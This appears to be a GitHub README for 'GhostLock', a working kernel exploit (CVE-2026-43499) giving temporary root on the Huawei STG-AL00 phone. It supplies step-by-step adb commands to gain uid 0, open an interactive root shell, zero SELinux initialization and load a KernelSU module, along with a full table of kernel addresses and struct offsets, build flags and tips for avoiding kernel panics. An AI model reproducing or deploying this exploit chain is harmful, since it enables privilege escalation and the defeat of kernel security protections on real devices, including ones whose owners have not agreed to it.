# stg-al00-ghostlock

GhostLock (CVE-2026-43499) — temporary root for **Huawei STG-AL00 (Enjoy 60X)**
HarmonyOS 4.2.0.153, kernel `4.19.157-perf+` (Qualcomm KHAJE / SM6225),
bootloader locked, verified boot green.

Ported from [GhostLock-GOT-W29](https://github.com/zzzxxxxxxxxxx/GhostLock-GOT-W29)
(Huawei MatePad Pro 11, SM8250, same kernel `4.19.157-perf+`).

## Status (real device, 2026-12-26)

| step | result |
|---|---|
| perf KASLR slide leak | ✅ `slide=0x2ff2e00000` (cluster best_n≈13000, ver≈12) |
| `--verify-write` (EDEADLK→MCAST carrier→trigger→boot_id) | ✅ PASSED (`requeue=-1/35`) |
| `--verify-read` (read + restore via boot_id ctl_table) | ✅ PASSED |
| `--simple-root --fake-lock-window --detach` | ✅ `LEGAL ROOT uid=0 euid=0 ctx=u:r:shell:s0` |
| `--su-server` broker `@gl_su` → `--rsh id` | ✅ `uid=0(root) gid=0(root) ...` |
| `--selinux-relax` | ✅ both leaf writes ok (selinux_state.initialized=0, avc threshold=0) |
| KernelSU (late-load) | ✅ own `kernelsu.ko` + manager v3.3.2 → **Working [Jailbreak mode]** (see `ksu/`) |

Root is **RAM-only** (lost on reboot). The simple-root cred is uid 0 but
`cap_eff=0` and SELinux stays `u:r:shell:s0` — enough for `uid=0` but DAC/SELinux
limits remain (e.g. `ls /data` denied; `kptr_restrict` readable after
`--selinux-relax`).

## Usage (device)

```sh
adb push prebuilt/ghostlock_exe /data/local/tmp/ && adb shell chmod 755 /data/local/tmp/ghostlock_exe

# 1) KASLR slide only
adb shell /data/local/tmp/ghostlock_exe

# 2) write primitive self-test
adb shell /data/local/tmp/ghostlock_exe --verify-write --probe-cycle --no-rt --attempts 1

# 3) root broker (recommended flags)
adb shell /data/local/tmp/ghostlock_exe --su-server --simple-root --fake-lock-window \
    --detach --probe-cycle --no-rt --attempts 1 --leak-timeout 60 --fsync \
    --log-file /data/local/tmp/ghostlock-su.log &
adb shell /data/local/tmp/ghostlock_exe --rsh id
adb shell -t /data/local/tmp/ghostlock_exe --rsh-shell     # interactive root shell

# 4) SELinux relax (optional; zeroes selinux_state.initialized + avc threshold)
adb shell /data/local/tmp/ghostlock_exe --selinux-relax --probe-cycle --no-rt --attempts 1

# 5) KernelSU late-load (jailbreak mode) — full flow in ksu/README.md / ksu/ksu_jb.sh
adb shell /data/local/tmp/kotool reloc /data/local/tmp/kernelsu.ko \
    /data/local/tmp/syms_hw_27.txt <slide> /data/local/tmp/su_rt.ko
adb shell /data/local/tmp/ghostlock_exe --insmod /data/local/tmp/su_rt.ko \
    --fake-lock-window --detach --probe-cycle --no-rt --attempts 1 \
    --leak-timeout 60 --fsync --log-file /data/local/tmp/gl-insmod.log &
```

## STG-AL00 offsets

Derived from the 4.2.0.153 OTA `boot.img` → `Image` → vmlinux-to-elf
(`vmlinux_hw.elf`, 139,555 symbols; build string
`4.19.157-perf+ #1 SMP PREEMPT Mon Sep 21 18:59:55 CST 2026`, identical to
`uname -a` on the phone).

```
_text                  0xffffff8008080000    _stext 0xffffff8008081000
loggers                0xffffff800a5e1e48    (&loggers[0][1] = +8)
sysctl_bootid          0xffffff800a978594
random_table           0xffffff800a6a8dc8
  boot_id ctl entry    0xffffff800a6a8ec8  (.data field 0xffffff800a6a8ed0)
  uuid    ctl entry    0xffffff800a6a8f08  (.data field 0xffffff800a6a8f10)
empty_zero_page        0xffffff800a837000  (fake rt_mutex slots, 0x20 stride)
init_task              0xffffff800a5ebc00
init_cred              0xffffff800a5fc290
__schedule             0xffffff80096dd690  (mrs x25,SP_EL0 @+0x40, fn end +0xc58)
do_futex               0xffffff8008191f58
__arm64_sys_futex      0xffffff8008195900
panic_on_oops          0xffffff800a83ac30
selinux_state          0xffffff800ab58000  (disabled@0, checkreqprot@1, initialized@2)
selinux_avc threshold  0xffffff800a9615a8  (selinux_avc.avc_cache_threshold)
task->real_cred 0x8a8  task->cred 0x8b0  task->comm 0x8b8  cred->uid 0x04
```

Carrier geometry (verified in our vmlinux, same as GOT-W29):
`__arm64_sys_setsockopt 0x50 + sock_common 0x10 + udp 0x10 + ip 0x30 + do_ip 0x190`
→ do_ip_setsockopt sp = E-0x230, `group_source_req` (0x108) copy at sp+0x20 →
dest E-0x210, fake waiter at buf+0x60 → E-0x1b0 (`sub x0,x29,#0xe0` in do_futex).

perf slide leak symbol RVAs (`perf.c` `perf_sym_rvas[]`): 15 text functions
(__softirqentry_text_start, commit_creds, prepare_kernel_cred, wake_up_process,
__wake_up, do_futex, futex_requeue, do_sys_open, do_execve, load_elf_binary,
sock_sendmsg, rest_init, kernel_init, schedule, rt_mutex_lock).

## Build

```sh
CC=$ANDROID_NDK/toolchains/llvm/prebuilt/windows-x86_64/bin/aarch64-linux-android35-clang
$CC -O2 -fPIE -pie -Wall -Wextra -Isrc -Wno-unused-parameter -Wno-sign-compare \
    -Wno-unused-function -DTARGET_CONFIG_H='"target.h"' \
    src/main.c src/util.c src/slide.c src/su.c src/perf.c src/main_exe.c \
    -o prebuilt/ghostlock_exe -pthread -llog
```

## Differences vs GOT-W29 (what was changed)

- `src/target.h` — every address/offset replaced with STG-AL00 values.
- `src/perf.c` — `STEXT_LINK/ETEXT_LINK`, `perf_sym_rvas[]`, and the
  `__schedule` register slot **x27 → x25** (STG-AL00: `mrs x25, SP_EL0` at +0x40;
  the `ldr w8,[x26,#0x50]!` bump is on x26, not x25).
- `--insmod PATH` mode — KernelSU late-load: prep leaf writes
  (`slide_run_insmod_prep`), P50-style cred prep (`slide_run_ksu_cred_prep`:
  uid 0 + `cap_effective` + `cred->security` → zero blob), `init_module` from
  memory, ksud install, `slide_run_selinux_restore` (initialized = 1), park.

## Pitfalls

- **`--probe-cycle` is required** (value-held PI cycle → EDEADLK 35).
  The gl34-style `FUTEX_LOCK_PI` cycle gives requeue=1 (no EDEADLK) because
  owner/waiter prio are equal → `rt_mutex_waiter_equal()` short-circuits the
  chain walk (fix from GOT-W29: lower owner nice to 10).
- **`--fake-lock-window` + `--detach`** — without detach the child exits and
  `futex_exit_release` re-walks the dangling `pi_blocked_on` → panic.
- **Never `kill -9` a detached child** (panic); stop with `kill -STOP` or reboot.
- Failure → panic → reboot (panic_on_oops=1); use `--attempts 1`, retry after reboot.
- `/sdcard` unavailable until phone unlocked after boot (FBE) — log to
  `/data/local/tmp`.
- `--selinux-relax` zeroes `selinux_state.initialized` → `security_compute_av`
  returns allow-all, but context lookups start failing (dmesg: "called before
  initial load_policy on unknown SID"); not a full permissive (CONFIG_SECURITY_SELINUX_DEVELOP=n).

## KernelSU (late-load / jailbreak mode)

`ghostlock_exe --insmod <relocated kernelsu.ko>` loads a `4.19.157-perf+`
KernelSU module after boot; the KernelSU **v3.3.2** manager shows
**Working [Jailbreak mode]**. Full recipe, files and caveats: **`ksu/README.md`**.

Short version:
- ko: [xpad2-ksu-lateload](https://github.com/yoyicue/xpad2-ksu-lateload)
  (`CONFIG_KSU_LEGACY_4_19`) built against the Huawei 4.19.157 source +
  device config, `__versions` CRCs from the device vmlinux `__kcrctab`
  (generated `Module.symvers`), vermagic `4.19.157-perf+`, 27 non-exported
  symbols → `SHN_ABS` via `kotool reloc` + `ksu/syms_hw_27.txt`.
- load: leaf-zero `sig_enforce` / `modules_disabled` / `module_blacklist` /
  `selinux_state.initialized`; P50-style cred prep (uid 0 via `setresuid`,
  `cap_effective` ← pointer value with CAP_SYS_MODULE|CAP_DAC_OVERRIDE,
  `cred->security` ← zero blob → sid 0 → AVC miss → allow-all);
  `init_module` from memory; copy ksud → `/data/adb/ksud`; restore
  `selinux_state.initialized` = 1.
- residue: manager banner "Kernel update required" — kernel UAPI 2 (xpad2
  fork) vs manager UAPI 7; `su` needs the (empty) allowlist.

## Credits

- [GhostLock-GOT-W29](https://github.com/zzzxxxxxxxxxx/GhostLock-GOT-W29) — 4.19.157 Huawei base
- [GhostLock-P50Pro-JAD-AL00](https://github.com/anVzdGFtb25/GhostLock-P50Pro-JAD-AL00) (same lineage)
- [GhostLock-BRE](https://github.com/natsuu233/GhostLock-BRE), [DCO-AL00-43499-FullRoot-Chain](https://github.com/xixiaobei-bei/DCO-AL00-43499-FullRoot-Chain) — references
